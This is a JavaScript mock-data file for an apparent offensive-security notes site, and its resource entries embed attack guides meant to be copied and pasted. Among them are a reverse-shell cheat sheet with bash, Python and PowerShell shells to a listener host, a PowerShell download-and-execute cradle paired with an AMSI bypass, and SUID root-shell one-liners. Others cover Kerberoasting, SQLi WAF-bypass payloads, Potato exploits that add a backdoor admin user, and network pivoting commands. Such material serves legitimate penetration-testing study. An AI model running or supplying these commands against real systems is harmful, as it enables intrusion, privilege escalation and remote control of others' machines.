// CyberForge OffSec Knowledge Vault - Data Repository

export const MOCK_USER = {
  id: "usr_curator_01",
  name: "Alex Vance",
  email: "alex.vance@cyberforge.io",
  avatar: "https://images.unsplash.com/photo-1534528741775-53994a69daeb?w=150&auto=format&fit=crop&q=80",
  title: "Senior Offensive Security Researcher & Red Teamer",
  isPremium: false, // User can toggle this in the top bar or profile
  savedResourcesCount: 14,
  downloadsCount: 38,
  joinedDate: "Jan 2025",
};

export const VAULT_STATS = {
  totalResources: "540+",
  customTools: "85+",
  automationScripts: "120+",
  payloadsCount: "2,500+",
  activeCategories: 12,
  lastUpdated: "Just now (v3.8.2)",
};

export const MOCK_CATEGORIES = [
  {
    id: "web-app",
    slug: "web-app",
    name: "Web Application Pentesting",
    icon: "Globe",
    color: "#00F0FF",
    count: 84,
    description: "SQLi, XSS, SSRF, JWT Attacks, GraphQL, Deserialization, API Security & Business Logic Bypasses."
  },
  {
    id: "active-directory",
    slug: "active-directory",
    name: "Active Directory & Kerberos",
    icon: "ShieldAlert",
    color: "#8B5CF6",
    count: 62,
    description: "Kerberoasting, AS-REP Roasting, BloodHound Cypher queries, DCSync, AD CS & Shadow Credentials."
  },
  {
    id: "linux-privesc",
    slug: "linux-privesc",
    name: "Linux Privilege Escalation",
    icon: "Terminal",
    color: "#10B981",
    count: 55,
    description: "SUID binaries, Sudoers exploits, Linux Capabilities, Kernel exploits, Cronjobs & Wildcards."
  },
  {
    id: "windows-privesc",
    slug: "windows-privesc",
    name: "Windows Privilege Escalation",
    icon: "Monitor",
    color: "#3B82F6",
    count: 48,
    description: "Token Impersonation, Unquoted Service Paths, DLL Hijacking, UAC Bypasses & Service Misconfigurations."
  },
  {
    id: "network",
    slug: "network",
    name: "Network & Infrastructure",
    icon: "Network",
    color: "#F59E0B",
    count: 73,
    description: "Nmap advanced flags, SMB/RPC enumeration, Chisel tunneling, Ligolo-ng pivoting & SNMP exploitation."
  },
  {
    id: "cloud-security",
    slug: "cloud-security",
    name: "Cloud Security & IAM",
    icon: "Cloud",
    color: "#EC4899",
    count: 39,
    description: "AWS IAM Privilege Escalation, Azure AD/Entra ID Pass-Through, GCP Security & Kubernetes misconfigs."
  },
  {
    id: "red-team",
    slug: "red-team",
    name: "Red Team & EDR Evasion",
    icon: "Zap",
    color: "#EF4444",
    count: 41,
    description: "AMSI/ETW Bypasses, C2 Infrastructure setup, Process Injection, Shellcode obfuscation & EDR Hooking."
  },
  {
    id: "scripts-automation",
    slug: "scripts-automation",
    name: "Custom Tools & Scripts",
    icon: "Code",
    color: "#06B6D4",
    count: 92,
    description: "Python Recon frameworks, Bash automation suites, PowerShell download cradles & Go multi-threaders."
  },
  {
    id: "cheat-sheets",
    slug: "cheat-sheets",
    name: "Cheat Sheets & One-Liners",
    icon: "FileText",
    color: "#A855F7",
    count: 110,
    description: "Reverse shells mega-list, Port forwarding recipes, Netcat/Socat cradles & OSINT query lists."
  },
  {
    id: "payloads-wordlists",
    slug: "payloads-wordlists",
    name: "Payloads & Wordlists",
    icon: "Cpu",
    color: "#14B8A6",
    count: 65,
    description: "Custom fuzzing lists, LFI/RFI bypass polyglots, SSTI payload matrices & XSS Filter Evasion lists."
  },
  {
    id: "mobile-security",
    slug: "mobile-security",
    name: "Mobile Pentesting (iOS/Android)",
    icon: "Smartphone",
    color: "#F97316",
    count: 28,
    description: "Frida hooking scripts, APK decompilation notes, iOS SSL Pinning Bypasses & Objection workflows."
  },
  {
    id: "real-world-writeups",
    slug: "real-world-writeups",
    name: "Real-World Engagement Writeups",
    icon: "BookOpen",
    color: "#6366F1",
    count: 34,
    description: "Anonymized real-world Red Team engagement writeups, Internal network takeovers & 0-day disclosures."
  },
];

export const MOCK_RESOURCES = [
  {
    id: "ad-kerberoasting-mastery",
    title: "Kerberoasting & AS-REP Roasting Warfare Guide",
    slug: "ad-kerberoasting-mastery",
    type: "note",
    category: "Active Directory & Kerberos",
    categorySlug: "active-directory",
    difficulty: "Intermediate",
    access: "Free",
    readingTime: "12 min read",
    updatedDate: "Updated 3 days ago",
    author: "Alex Vance (Curator)",
    filePath: "active-directory/kerberos/kerberoasting_guide.md",
    downloadFileName: "kerberoasting_guide.md",
    tags: ["Active Directory", "Kerberos", "Impacket", "Rubeus", "Hashcat"],
    shortDesc: "Complete field playbook for extracting Service Principal Names (SPN) tickets, offline hash cracking strategies, and bloodhound hunting queries.",
    fullDescription: `
# Kerberoasting & AS-REP Roasting Field Playbook

Kerberoasting is a technique that allows an attacker with a valid domain account to request service tickets (TGS) for service accounts registered in Active Directory via Service Principal Names (SPNs). The returned TGS is encrypted with the NTLM hash of the service account's password, allowing offline brute-force cracking.

---

## 1. Quick Enumeration (PowerView & Impacket)

### Using Impacket GetUserSPNs.py
\`\`\`bash
# Enumerate and request TGS hashes directly in hashcat format
impacket-GetUserSPNs domain.local/username:password -dc-ip 10.10.10.100 -request -outputfile kerberoast_hashes.txt

# Using Kerberos Authentication (Pass-The-Ticket)
export KRB5CCNAME=/tmp/ticket.ccache
impacket-GetUserSPNs domain.local/username -k -no-pass -dc-ip 10.10.10.100 -request
\`\`\`

### Using Rubeus (Windows / C#)
\`\`\`powershell
# Kerberoast all user accounts with SPNs set
.\\Rubeus.exe kerberoast /outfile:hashes.txt /stats

# Targeted Kerberoasting for accounts with high-value SPNs (e.g. MSSQL)
.\\Rubeus.exe kerberoast /spn:MSSQLSvc/db01.domain.local:1433 /outfile:mssql_hash.txt
\`\`\`

---

## 2. AS-REP Roasting (Accounts without Pre-Authentication)

If a user account has the \`DONT_REQ_PREAUTH\` property set, any unauthenticated attacker can request an AS-REP ticket for that user and extract the encrypted cipher text to crack offline.

\`\`\`bash
# Extract AS-REP hashes without credentials
impacket-GetNPUsers domain.local/ -no-pass -usersfile users.txt -format hashcat -outputfile asrep_hashes.txt
\`\`\`

---

## 3. Hashcat Cracking Recipes

\`\`\`bash
# Crack Kerberoast TGS (Mode 13100 for krb5tgs)
hashcat -m 13100 -a 0 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# Crack AS-REP Hash (Mode 18200 for krb5asrep)
hashcat -m 18200 -a 0 asrep_hashes.txt /usr/share/wordlists/rockyou.txt --force
\`\`\`

---

## 4. BloodHound Cypher Queries for Hunting

\`\`\`cypher
// Find all Kerberoastable accounts with AdminCount=1
MATCH (u:User {isadmincount: true}) WHERE u.hasspn = true RETURN u

// Find shortest path from Kerberoastable user to Domain Admin
MATCH p=shortestPath((u:User {hasspn: true})-[*1..]->(g:Group {name: 'DOMAIN ADMINS@DOMAIN.LOCAL'})) RETURN p
\`\`\`
`,
    codeSnippet: `impacket-GetUserSPNs domain.local/username:password -dc-ip 10.10.10.100 -request -outputfile kerberoast_hashes.txt`,
    commandToRun: `impacket-GetUserSPNs domain.local/user:pass -dc-ip 10.10.10.100 -request`,
  },

  {
    id: "linux-privesc-suid-capabilities",
    title: "Linux PrivEsc: SUID Binaries & Capabilities Matrix",
    slug: "linux-privesc-suid-capabilities",
    type: "cheatsheet",
    category: "Linux Privilege Escalation",
    categorySlug: "linux-privesc",
    difficulty: "Beginner",
    access: "Free",
    readingTime: "8 min read",
    updatedDate: "Updated 1 week ago",
    author: "Alex Vance (Curator)",
    filePath: "linux-privesc/suid_capabilities_matrix.md",
    downloadFileName: "suid_privesc_matrix.md",
    tags: ["Linux", "PrivEsc", "SUID", "Capabilities", "GTFOBins"],
    shortDesc: "Curated GTFOBins one-liner cheatsheet for root escalation via misconfigured SUID binaries, Cap_setuid, and Sudoers wildcards.",
    fullDescription: `
# Linux PrivEsc: SUID & Capabilities Cheat Sheet

## 1. Finding SUID Files & Capabilities

\`\`\`bash
# Find all SUID files owned by root
find / -perm -4000 -type f -exec ls -la {} + 2>/dev/null

# Find capabilities enabled on binaries
getcap -r / 2>/dev/null
\`\`\`

---

## 2. Top SUID Exploitation One-Liners

### Python SUID
\`\`\`bash
/usr/bin/python3 -c 'import os; os.execl("/bin/sh", "sh", "-p")'
\`\`\`

### Find SUID
\`\`\`bash
find . -exec /bin/sh -p \\; -quit
\`\`\`

### Nmap SUID (Older Nmap <= 5.21)
\`\`\`bash
nmap --interactive
nmap> !sh
\`\`\`

### Vim / Vi SUID
\`\`\`bash
vim -c ':py3 import os; os.execl("/bin/sh", "sh", "-c", "reset;exec /bin/sh -p")'
\`\`\`

### Env SUID
\`\`\`bash
/usr/bin/env /bin/sh -p
\`\`\`

---

## 3. Dangerous Capabilities Exploitation

If binary has \`cap_setuid+ep\` set:

\`\`\`bash
# Python Cap_setuid
/usr/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# Perl Cap_setuid
/usr/bin/perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/bash";'
\`\`\`
`,
    codeSnippet: `find / -perm -4000 -type f -exec ls -la {} + 2>/dev/null`,
    commandToRun: `find / -perm -4000 -type f 2>/dev/null`,
  },

  {
    id: "bloodhound-custom-recon-suite",
    title: "BloodHound Cypher Query Vault & AD Recon Suite",
    slug: "bloodhound-custom-recon-suite",
    type: "tool",
    category: "Active Directory & Kerberos",
    categorySlug: "active-directory",
    difficulty: "Advanced",
    access: "Premium",
    readingTime: "15 min read",
    updatedDate: "Updated yesterday",
    author: "Alex Vance (Curator)",
    filePath: "active-directory/tools/bloodhound_custom_queries.json",
    downloadFileName: "bloodhound_custom_queries.json",
    tags: ["Active Directory", "BloodHound", "Cypher", "Red Team", "AD CS"],
    shortDesc: "Over 45 custom BloodHound v4/v5 Cypher queries to discover AD CS vulnerable templates, Shadow Credentials, constrained delegation paths & ESC1-ESC8 attack routes.",
    isPremiumBlurred: true,
    fullDescription: `
# BloodHound Custom Cypher Query Vault (v5 Compatible)

This file contains our proprietary collection of 45+ specialized Neo4j Cypher queries used on real-world Red Team engagements to expose stealthy attack vectors that standard BloodHound pre-built queries miss.

---

## Premium Preview (Snippets)

### Query 1: Find Vulnerable AD CS Certificate Templates (ESC1 & ESC6)
\`\`\`cypher
MATCH (u:User)-[r:Enroll]->(ct:CertTemplate)
WHERE ct.enrollee_supplies_subject = true AND ct.requires_manager_approval = false
RETURN u.name AS Attacker, ct.name AS VulnerableTemplate, ct.pki_extended_key_usage AS EKU
\`\`\`

### Query 2: Find Users with KeyCredentialLink Access (Shadow Credentials)
\`\`\`cypher
MATCH (u:User)-[r:AddKeyCredentialLink]->(c:Computer)
RETURN u.name AS Attacker, c.name AS TargetComputer
\`\`\`

---

🔒 **PREMIUM CONTENT LOCKED**
*Upgrade to CyberForge Vault Pass to download the full \`bloodhound_custom_queries.json\` import package and access all 45+ advanced Cypher queries, AD CS exploit chains, and automated analysis scripts.*
`,
    codeSnippet: `MATCH (u:User)-[r:Enroll]->(ct:CertTemplate) WHERE ct.enrollee_supplies_subject = true RETURN u, ct`,
    commandToRun: `python3 -m bloodhound_importer -f ad_data.json --custom-queries bloodhound_custom_queries.json`,
  },

  {
    id: "nmap-stealth-enumeration-script",
    title: "Automated Nmap + Masscan Dual-Stage Recon Suite",
    slug: "nmap-stealth-enumeration-script",
    type: "script",
    category: "Custom Tools & Scripts",
    categorySlug: "scripts-automation",
    difficulty: "Intermediate",
    access: "Free",
    readingTime: "6 min read",
    updatedDate: "Updated 5 days ago",
    author: "Alex Vance (Curator)",
    filePath: "scripts/python/auto_recon_scanner.py",
    downloadFileName: "auto_recon_scanner.py",
    tags: ["Python", "Nmap", "Masscan", "Automation", "Recon"],
    shortDesc: "Fast Python 3 script combining Masscan rate-limiting for 65,535 TCP port discovery with targeted Nmap NSE service fingerprinting & output formatting.",
    fullDescription: `
# AutoRecon Dual-Stage Masscan + Nmap Python Script

A lightweight, multi-threaded Python 3 script that speeds up external and internal subnet recon by running a ultra-fast Masscan sweep first, followed immediately by targeted Nmap version and default script checks.

---

## Script Code (\`auto_recon_scanner.py\`)

\`\`\`python
#!/usr/bin/env python3
import subprocess
import re
import sys
import os
import argparse

def banner():
    print("""
  ╔════════════════════════════════════════════════════════╗
  ║ CyberForge AutoRecon - Masscan + Nmap Pipeline v2.4    ║
  ╚════════════════════════════════════════════════════════╝
    """)

def run_masscan(target, rate=2000, interface="eth0"):
    print(f"[+] Launching Masscan sweep on target {target} (rate={rate})...")
    cmd = f"sudo masscan -p1-65535 {target} --rate={rate} -e {interface} --router-ip 10.10.10.1 -oL masscan_out.txt"
    subprocess.run(cmd, shell=True)
    
    ports = []
    if os.path.exists("masscan_out.txt"):
        with open("masscan_out.txt") as f:
            for line in f:
                if line.startswith("open"):
                    parts = line.split()
                    if len(parts) >= 3:
                        ports.append(parts[2])
    return sorted(list(set(ports)))

def run_nmap(target, open_ports):
    if not open_ports:
        print("[-] No open ports found in Masscan phase.")
        return
    ports_str = ",".join(open_ports)
    print(f"[+] Found {len(open_ports)} open ports: {ports_str}")
    print("[+] Executing targeted Nmap service scan & default scripts...")
    
    nmap_cmd = f"nmap -sC -sV -p{ports_str} {target} -oA nmap_detailed_results"
    subprocess.run(nmap_cmd, shell=True)
    print("[✓] Scan complete! Results saved to nmap_detailed_results.nmap")

if __name__ == "__main__":
    banner()
    if len(sys.argv) < 2:
        print("Usage: python3 auto_recon_scanner.py <TARGET_IP>")
        sys.exit(1)
    target_ip = sys.argv[1]
    ports = run_masscan(target_ip)
    run_nmap(target_ip, ports)
\`\`\`

---

## How to Run
\`\`\`bash
chmod +x auto_recon_scanner.py
python3 auto_recon_scanner.py 10.10.10.185
\`\`\`
`,
    codeSnippet: `python3 auto_recon_scanner.py 10.10.10.185`,
    commandToRun: `python3 auto_recon_scanner.py 10.10.10.185`,
  },

  {
    id: "web-sqli-waf-bypass-polyglots",
    title: "SQLi WAF Bypass Polyglots & Time-Based Extraction Toolkit",
    slug: "web-sqli-waf-bypass-polyglots",
    type: "payload",
    category: "Web Application Pentesting",
    categorySlug: "web-app",
    difficulty: "Advanced",
    access: "Premium",
    readingTime: "14 min read",
    updatedDate: "Updated 2 days ago",
    author: "Alex Vance (Curator)",
    filePath: "web-app/sqli/waf_bypass_polyglots.md",
    downloadFileName: "sqli_waf_bypasses.txt",
    tags: ["SQLi", "Web App", "WAF Bypass", "MySQL", "PostgreSQL", "MSSQL"],
    shortDesc: "Custom SQL injection payload library for bypassing Cloudflare, ModSecurity, and AWS WAF filters using inline comments, encoding tricks & time-based exfiltration.",
    isPremiumBlurred: true,
    fullDescription: `
# SQL Injection WAF Bypass Polyglot Collection

Modern Web Application Firewalls (WAFs) aggressively monitor requests for signatures like \`UNION SELECT\`, \`OR 1=1\`, and \`SLEEP()\`. This payload collection provides field-tested Obfuscation Polyglots for MySQL, PostgreSQL, MSSQL, and Oracle databases.

---

## MySQL WAF Bypass Techniques

### 1. Comment Obfuscation & Version Injection
\`\`\`sql
/*!50000SELECT*/ /*!500001,2,GROUP_CONCAT(schema_name)*/ FROM /*!50000information_schema.schemata*/
\`\`\`

### 2. Space Filter Evasion (Hex / URL / Newlines)
\`\`\`sql
%0aUNION%0aSELECT%0a1,2,user(),version()%23
\`\`\`

---

🔒 **PREMIUM CONTENT LOCKED**
*Upgrade to CyberForge Vault Pass to unlock the full SQLi Polyglot payload bank (200+ payloads for MySQL, PostgreSQL, MSSQL, Oracle), Python time-based exfiltration script, and ModSecurity rule bypass matrix.*
`,
    codeSnippet: `/*!50000SELECT*/ /*!500001,2,GROUP_CONCAT(table_name)*/ FROM /*!50000information_schema.tables*/`,
    commandToRun: `sqlmap -u "https://target.com/page.php?id=1" --tamper=between,randomcase,space2comment`,
  },

  {
    id: "amsi-etw-bypass-powershell-csharp",
    title: "AMSI & ETW Patching Memory Mechanics (C# & PowerShell)",
    slug: "amsi-etw-bypass-powershell-csharp",
    type: "note",
    category: "Red Team & EDR Evasion",
    categorySlug: "red-team",
    difficulty: "Red Team",
    access: "Premium",
    readingTime: "18 min read",
    updatedDate: "Updated 4 days ago",
    author: "Alex Vance (Curator)",
    filePath: "red-team/evasion/amsi_etw_patching_guide.md",
    downloadFileName: "amsi_bypass_harness.cs",
    tags: ["Red Team", "AMSI", "ETW", "EDR Evasion", "PowerShell", "C#"],
    shortDesc: "In-memory patching of AmsiScanBuffer and EtwEventWrite instructions in current process memory using VirtualProtect and Marshalling.",
    isPremiumBlurred: true,
    fullDescription: `
# AMSI & ETW Memory Patching Architecture

Anti-Malware Scan Interface (AMSI) and Event Tracing for Windows (ETW) are primary telemetry streams leveraged by modern EDRs (Defender for Endpoint, CrowdStrike, SentinelOne) to inspect in-memory execution of script host engines (PowerShell, WScript, C# Assembly.Load).

---

## 1. AMSI Patching Mechanics (x64)

The core strategy patches the start of \`amsi.dll!AmsiScanBuffer\` with a \`MOV EAX, 80070057h\` (E_INVALIDARG) followed by a \`RET\` instruction, causing AMSI to immediately return without scanning the memory buffer.

### C# In-Memory Patch Code Snippet
\`\`\`csharp
using System;
using System.Runtime.InteropServices;

public class AMSIBypass {
    [DllImport("kernel32.dll")]
    public static extern IntPtr LoadLibrary(string name);

    [DllImport("kernel32.dll")]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string name);

    [DllImport("kernel32.dll")]
    public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);

    // [Premium code omitted...]
}
\`\`\`

---

🔒 **PREMIUM CONTENT LOCKED**
*Upgrade to CyberForge Vault Pass to access full compilable C# source code for AMSI & ETW hardware breakpoint bypass, unhooking ntdll.dll from memory, and EDR evasion obfuscation templates.*
`,
    codeSnippet: `[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)`,
    commandToRun: `powershell -ep bypass -c "IEX (New-Object Net.WebClient).DownloadString('http://10.10.14.2/bypass.ps1')"`,
  },

  {
    id: "reverse-shell-mega-cheatsheet",
    title: "OffSec Reverse Shell Mega One-Liner Generator & Cheatsheet",
    slug: "reverse-shell-mega-cheatsheet",
    type: "cheatsheet",
    category: "Cheat Sheets & One-Liners",
    categorySlug: "cheat-sheets",
    difficulty: "Beginner",
    access: "Free",
    readingTime: "10 min read",
    updatedDate: "Updated 1 week ago",
    author: "Alex Vance (Curator)",
    filePath: "cheat-sheets/reverse_shells_megalist.md",
    downloadFileName: "reverse_shells_megalist.md",
    tags: ["Reverse Shell", "One-Liners", "Bash", "Python", "PowerShell", "Socat", "NC"],
    shortDesc: "Instant copy-paste reverse shell one-liners for Bash, Python 2/3, PowerShell, PHP, Perl, Ruby, Netcat OpenBSD, Socat & Awk.",
    fullDescription: `
# OffSec Reverse Shell One-Liner Cheatsheet

Always replace \`10.10.14.5\` with your LHOST and \`4444\` with your LPORT.

---

## 1. Bash Reverse Shells
\`\`\`bash
bash -i >& /dev/tcp/10.10.14.5/4444 0>&1

# UDP Bash
bash -i >& /dev/udp/10.10.14.5/4444 0>&1
\`\`\`

---

## 2. Python 3 Reverse Shell
\`\`\`python
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.5",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn("/bin/bash")'
\`\`\`

---

## 3. PowerShell One-Liner Download Cradles
\`\`\`powershell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('10.10.14.5',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
\`\`\`

---

## 4. Fully Interactive TTY Upgrades

\`\`\`bash
# Inside reverse shell:
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Press Ctrl+Z
stty raw -echo; fg
reset
export TERM=xterm-256color
stty rows 38 cols 140
\`\`\`
`,
    codeSnippet: `bash -i >& /dev/tcp/10.10.14.5/4444 0>&1`,
    commandToRun: `nc -lvnp 4444`,
  },

  {
    id: "windows-token-impersonation-uac",
    title: "Windows PrivEsc: Token Impersonation & UAC Bypass Techniques",
    slug: "windows-token-impersonation-uac",
    type: "note",
    category: "Windows Privilege Escalation",
    categorySlug: "windows-privesc",
    difficulty: "Intermediate",
    access: "Free",
    readingTime: "11 min read",
    updatedDate: "Updated 2 weeks ago",
    author: "Alex Vance (Curator)",
    filePath: "windows-privesc/token_impersonation_uac.md",
    downloadFileName: "token_impersonation.md",
    tags: ["Windows", "PrivEsc", "SeImpersonate", "JuicyPotato", "PrintSpoofer", "GodPotato"],
    shortDesc: "Exploiting SeImpersonatePrivilege and SeAssignPrimaryTokenPrivilege with PrintSpoofer, GodPotato, and RoguePotato for instant SYSTEM shell.",
    fullDescription: `
# Windows Token Impersonation & Potato Exploits

If an service account (like \`NT AUTHORITY\\LOCAL SERVICE\` or \`IIS APPPOOL\\DefaultAppPool\`) has \`SeImpersonatePrivilege\` or \`SeAssignPrimaryTokenPrivilege\` enabled, you can escalate directly to \`NT AUTHORITY\\SYSTEM\`.

---

## 1. Checking Privileges
\`\`\`cmd
whoami /priv
\`\`\`

Look for:
- \`SeImpersonatePrivilege\` -> Enabled
- \`SeAssignPrimaryTokenPrivilege\` -> Enabled

---

## 2. PrintSpoofer (Windows Server 2016/2019 / Win10)
\`\`\`cmd
PrintSpoofer.exe -i -c cmd
\`\`\`

---

## 3. GodPotato (Windows Server 2012 - 2022 / Win11)
\`\`\`cmd
GodPotato.exe -cmd "cmd /c net user hacker Pass123! /add && net localgroup Administrators hacker /add"
\`\`\`

---

## 4. RoguePotato (Windows Server 2019 without Spooler)
\`\`\`cmd
RoguePotato.exe -r 10.10.14.5 -e "C:\\temp\\nc.exe 10.10.14.5 4444 -e cmd.exe" -l 9999
\`\`\`
`,
    codeSnippet: `PrintSpoofer.exe -i -c cmd`,
    commandToRun: `whoami /priv`,
  },

  {
    id: "aws-iam-privesc-escalation-vectors",
    title: "AWS IAM Privilege Escalation Vector Matrix (21 Paths)",
    slug: "aws-iam-privesc-escalation-vectors",
    type: "note",
    category: "Cloud Security & IAM",
    categorySlug: "cloud-security",
    difficulty: "Advanced",
    access: "Premium",
    readingTime: "16 min read",
    updatedDate: "Updated 3 days ago",
    author: "Alex Vance (Curator)",
    filePath: "cloud-security/aws/iam_privesc_vectors.md",
    downloadFileName: "aws_iam_privesc_cheatsheet.md",
    tags: ["AWS", "Cloud", "IAM", "Pacu", "PrivEsc", "CloudTrail"],
    shortDesc: "Detailed breakdown of 21 misconfigured AWS IAM permission vectors allowing an unprivileged user to escalate to AdministratorAccess.",
    isPremiumBlurred: true,
    fullDescription: `
# AWS IAM Privilege Escalation Vectors

In AWS, policies grant granular API actions. When misconfigured, seemingly limited IAM permissions can allow users to modify policy documents, create access keys for root/admin roles, or attach existing Administrator policies to themselves.

---

## 1. \`iam:CreatePolicyVersion\` Escalation
If a user can create a new version of an attached IAM policy, they can set the new version as default with \`Effect: Allow, Action: *, Resource: *\`.

\`\`\`bash
aws iam create-policy-version --policy-arn arn:aws:iam::123456789012:policy/MyPolicy --policy-document file://admin_policy.json --set-as-default
\`\`\`

---

## 2. \`iam:SetDefaultPolicyVersion\`
\`\`\`bash
aws iam set-default-policy-version --policy-arn arn:aws:iam::123456789012:policy/MyPolicy --version-id v2
\`\`\`

---

🔒 **PREMIUM CONTENT LOCKED**
*Upgrade to CyberForge Vault Pass to access all 21 AWS IAM Privilege Escalation attack scripts, Pacu module configurations, and Terraform detection rules.*
`,
    codeSnippet: `aws iam create-policy-version --policy-arn arn:aws:iam::ACCOUNT:policy/TargetPolicy --policy-document file://admin.json --set-as-default`,
    commandToRun: `pacu --session aws_audit`,
  },

  {
    id: "chisel-ligolo-pivoting-mastery",
    title: "Internal Pivoting: Chisel, Ligolo-ng & SSH Tunneling Recipes",
    slug: "chisel-ligolo-pivoting-mastery",
    type: "cheatsheet",
    category: "Network & Infrastructure",
    categorySlug: "network",
    difficulty: "Intermediate",
    access: "Free",
    readingTime: "9 min read",
    updatedDate: "Updated 1 week ago",
    author: "Alex Vance (Curator)",
    filePath: "network/pivoting/chisel_ligolo_recipes.md",
    downloadFileName: "pivoting_recipes.md",
    tags: ["Network", "Pivoting", "Chisel", "Ligolo-ng", "SSH", "SOCKS5"],
    shortDesc: "Fast reference for tunneling internal subnets via Chisel SOCKS5 proxy and Ligolo-ng TUN interfaces for seamless Nmap, Burp Suite & Metasploit routing.",
    fullDescription: `
# Internal Network Pivoting & Tunneling Cheatsheet

## 1. Ligolo-ng (Recommended Modern Pivot)

Ligolo-ng establishes a full TUN interface, allowing ICMP, SYN scans, and direct IP routing without relying on SOCKS proxies.

### On Attacker Box (Proxy)
\`\`\`bash
sudo ip tuntap add user $(whoami) mode tun dev ligolo
sudo ip link set ligolo up

# Start proxy server
./proxy -selfcert -laddr 0.0.0.0:11601
\`\`\`

### On Pivot Host (Agent)
\`\`\`bash
# Connect back to attacker
./agent -connect 10.10.14.5:11601 -ignore-cert
\`\`\`

### Route Internal Subnet on Attacker
\`\`\`bash
# In proxy session console:
session
1
start

# In another terminal on attacker:
sudo ip route add 172.16.10.0/24 dev ligolo
\`\`\`

---

## 2. Chisel SOCKS5 Tunneling

### On Attacker Box
\`\`\`bash
chisel server -p 8000 --reverse
\`\`\`

### On Victim Pivot Host
\`\`\`bash
./chisel client 10.10.14.5:8000 R:socks
\`\`\`

Now configure \`/etc/proxychains4.conf\` with \`socks5 127.0.0.1 1080\`.
`,
    codeSnippet: `chisel server -p 8000 --reverse`,
    commandToRun: `proxychains4 nmap -sT -Pn 172.16.10.15`,
  },

  {
    id: "custom-fuzzing-wordlists-bundle",
    title: "OffSec Custom Fuzzing Wordlists & Polyglot Payload Bundle",
    slug: "custom-fuzzing-wordlists-bundle",
    type: "wordlist",
    category: "Payloads & Wordlists",
    categorySlug: "payloads-wordlists",
    difficulty: "Intermediate",
    access: "Premium",
    readingTime: "5 min read",
    updatedDate: "Updated 4 days ago",
    author: "Alex Vance (Curator)",
    filePath: "payloads-wordlists/custom_fuzzing_bundle.tar.gz",
    downloadFileName: "custom_fuzzing_bundle.tar.gz",
    tags: ["Wordlist", "Payloads", "FFUF", "Gobuster", "LFI", "SSTI", "API"],
    shortDesc: "Hand-curated, deduplicated wordlists for hidden API endpoints, cloud buckets, SSTI engines, LFI path traversal bypasses & high-frequency parameter discovery.",
    isPremiumBlurred: true,
    fullDescription: `
# Custom Fuzzing & Parameter Discovery Wordlist Bundle

Standard SecLists are great, but contain noise. This bundle contains highly filtered, deduplicated dictionaries compiled from real bounty engagements and internal network pentests over 5 years.

---

## Included Dictionaries:
1. \`api_hidden_v1_v2_params.txt\` (4,200 entries) - Parameter discovery for REST, GraphQL, and gRPC endpoints.
2. \`lfi_path_traversal_polyglots.txt\` (850 entries) - Null byte, UTF-8, double URL encoded LFI paths.
3. \`ssti_engine_payload_matrix.txt\` (320 entries) - Jinja2, Twig, Freemarker, Pebble, Velocity polyglots.
4. \`ad_cs_certificate_templates_wordlist.txt\` (150 entries) - Common Enterprise CA template names.

---

🔒 **PREMIUM CONTENT LOCKED**
*Upgrade to CyberForge Vault Pass to download the entire \`custom_fuzzing_bundle.tar.gz\` package and receive monthly automated wordlist updates.*
`,
    codeSnippet: `ffuf -w api_hidden_params.txt -u https://target.com/api/user?FUZZ=1 -mc 200,302`,
    commandToRun: `ffuf -w api_hidden_params.txt -u https://target.com/api/v1/resource?FUZZ=test`,
  },

  {
    id: "osint-investigation-framework-tools",
    title: "OSINT Threat Intelligence & Infrastructure Mapping Playbook",
    slug: "osint-investigation-framework-tools",
    type: "note",
    category: "Cheat Sheets & One-Liners",
    categorySlug: "cheat-sheets",
    difficulty: "Beginner",
    access: "Free",
    readingTime: "10 min read",
    updatedDate: "Updated 3 weeks ago",
    author: "Alex Vance (Curator)",
    filePath: "cheat-sheets/osint_infrastructure_mapping.md",
    downloadFileName: "osint_playbook.md",
    tags: ["OSINT", "Shodan", "Censys", "Subdomains", "Recon", "EASM"],
    shortDesc: "Step-by-step passive OSINT methodology utilizing Shodan dorks, Certificate Transparency logs, Amass, Subfinder & GitHub secret scraping.",
    fullDescription: `
# OSINT & Attack Surface Mapping Playbook

## 1. Certificate Transparency Log Enumeration

Extract all subdomains for a target domain via crt.sh JSON API:

\`\`\`bash
curl -s "https://crt.sh/?q=%.example.com&output=json" | jq -r '.[].name_value' | sed 's/\\*\\.//g' | sort -u
\`\`\`

---

## 2. Shodan Advanced Search Dorks

\`\`\`text
# Find exposed SSL certificates for corporate domain
ssl:"targetdomain.com"

# Find unauthenticated Jenkins build servers
http.title:"Dashboard [Jenkins]" port:8080

# Find exposed Kibana dashboards
http.title:"Kibana" "kibanaVersion"
\`\`\`

---

## 3. GitHub Secret & API Key Hunting

\`\`\`bash
# Search for committed AWS keys or API tokens using Trufflehog
trufflehog github --org=target-org --only-verified
\`\`\`
`,
    codeSnippet: `curl -s "https://crt.sh/?q=%.target.com&output=json" | jq -r '.[].name_value' | sort -u`,
    commandToRun: `subfinder -d target.com -o subdomains.txt`,
  },
];

export const MOCK_PREMIUM_FEATURES = [
  {
    title: "Complete 540+ Vault Access",
    desc: "Unrestricted access to all personal pentesting notes, private research writeups, and deep methodologies.",
    icon: "ShieldCheck"
  },
  {
    title: "Exclusive Custom Tools & Scripts",
    desc: "Download battle-tested Python recon suites, C# EDR bypass harnesses, and PowerShell download cradles.",
    icon: "Code"
  },
  {
    title: "Curated Payloads & Wordlist Bundles",
